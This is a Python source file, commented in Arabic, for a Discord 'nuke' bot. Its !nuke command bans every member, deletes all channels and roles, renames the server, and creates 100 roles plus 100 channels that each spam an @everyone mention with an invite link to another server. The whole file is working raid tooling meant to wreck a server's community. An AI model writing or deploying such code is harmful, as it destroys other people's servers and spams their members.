import discord
from discord.ext import commands
import os

# قم بتغيير هذا إلى توكن البوت الخاص بك
TOKEN = os.getenv("DISCORD_BOT_TOKEN") # قراءة التوكن من متغير البيئة

# قم بتغيير هذا إلى معرفات المستخدمين المسموح لهم بتشغيل أمر التدمير
# تأكد من أن معرف المستخدم الخاص بك موجود هنا
AUTHORIZED_USERS = [1004948341769121803, 1371433933471879243] # معرفات المستخدمين المسموح لهم بتشغيل الأمر

intents = discord.Intents.default()
intents.members = True  # لتتمكن من الوصول إلى قائمة الأعضاء
intents.message_content = True # للسماح للبوت بقراءة محتوى الرسائل

bot = commands.Bot(command_prefix='!', intents=intents)

@bot.event
async def on_ready():
    print(f'البوت جاهز و متصل بـ {bot.user.name} (ID: {bot.user.id})')
    print('------')

@bot.command()
@commands.is_owner() # يمكن استخدام هذا لتقييد الأمر على مالك البوت فقط
async def nuke(ctx):
    if ctx.author.id not in AUTHORIZED_USERS:
        await ctx.send("ليس لديك الصلاحيات لتشغيل هذا الأمر.")
        return

    await ctx.send("بدء عملية التدمير... هذه العملية لا رجعة فيها!")

    guild = ctx.guild

    # 1. تبنيد جميع الأعضاء
    for member in guild.members:
        if member != bot.user and member != guild.owner:
            try:
                await member.ban(reason="Nuked by bot")
                print(f'تم تبنيد: {member.name}')
            except discord.Forbidden:
                print(f'لا يمكن تبنيد: {member.name} (لا توجد صلاحيات كافية)')
            except Exception as e:
                print(f'حدث خطأ أثناء تبنيد {member.name}: {e}')

    # 2. حذف جميع القنوات
    for channel in guild.channels:
        try:
            await channel.delete()
            print(f'تم حذف القناة: {channel.name}')
        except discord.Forbidden:
            print(f'لا يمكن حذف القناة: {channel.name} (لا توجد صلاحيات كافية)')
        except Exception as e:
            print(f'حدث خطأ أثناء حذف القناة {channel.name}: {e}')

    # 3. حذف جميع الأدوار (باستثناء دور @everyone ودور البوت نفسه)
    for role in guild.roles:
        if role.name != "@everyone" and role != guild.me.top_role:
            try:
                await role.delete(reason="Nuked by bot")
                print(f'تم حذف الدور: {role.name}')
            except discord.Forbidden:
                print(f'لا يمكن حذف الدور: {role.name} (لا توجد صلاحيات كافية)')
            except Exception as e:
                print(f'حدث خطأ أثناء حذف الدور {role.name}: {e}')

    # 4. تغيير اسم السيرفر
    try:
        await guild.edit(name="𝗞𝗶𝗻𝗴 𝗣𝗮𝗿𝗮𝘆𝗺 𝗮𝗕𝗨 𝗾𝗵𝘁 !") # يمكنك تغيير هذا الاسم
        print('تم تغيير اسم السيرفر.')
    except discord.Forbidden:
        print('لا يمكن تغيير اسم السيرفر (لا توجد صلاحيات كافية)')
    except Exception as e:
        print(f'حدث خطأ أثناء تغيير اسم السيرفر: {e}')

    # 4. إنشاء رتب جديدة
    new_role_name = "𝗞𝗶𝗻𝗴 𝗣𝗮𝗿𝗮𝘆𝗺 𝗮𝗕𝗨 𝗾𝗵𝘁 !"
    for _ in range(100): # عدد الرتب الجديدة (تم زيادته بناءً على طلب المستخدم)
        try:
            await guild.create_role(name=new_role_name)
            print(f'تم إنشاء الدور: {new_role_name}')
        except discord.Forbidden:
            print(f'لا يمكن إنشاء الدور: {new_role_name} (لا توجد صلاحيات كافية)')
        except Exception as e:
            print(f'حدث خطأ أثناء إنشاء الدور {new_role_name}: {e}')

    # 5. إنشاء قنوات جديدة وإرسال منشن
    new_channel_names = [f"𝗞𝗶𝗻𝗴 𝗣𝗮𝗿𝗮𝘆𝗺 𝗮𝗕𝗨 𝗾𝗵𝘁 !-{i+1}" for i in range(100)] # عدد القنوات الجديدة (تم زيادته بناءً على طلب المستخدم)
    for channel_name in new_channel_names:
        try:
            new_channel = await guild.create_text_channel(channel_name)
            await new_channel.send("** __ 𝗞𝗶𝗻𝗴 𝗣𝗮𝗿𝗮𝘆𝗺 𝗮𝗕𝗨 𝗾𝗵𝘁 !\n\nحياكم : discord.gg/7cc __ ** @everyone @here")
            print(f'تم إنشاء القناة: {channel_name} وإرسال رسالة.')
        except discord.Forbidden:
            print(f'لا يمكن إنشاء القناة: {channel_name} أو إرسال رسالة (لا توجد صلاحيات كافية)')
        except Exception as e:
            print(f'حدث خطأ أثناء إنشاء القناة {channel_name}: {e}')

    await ctx.send("عملية التدمير اكتملت!")

bot.run(TOKEN)

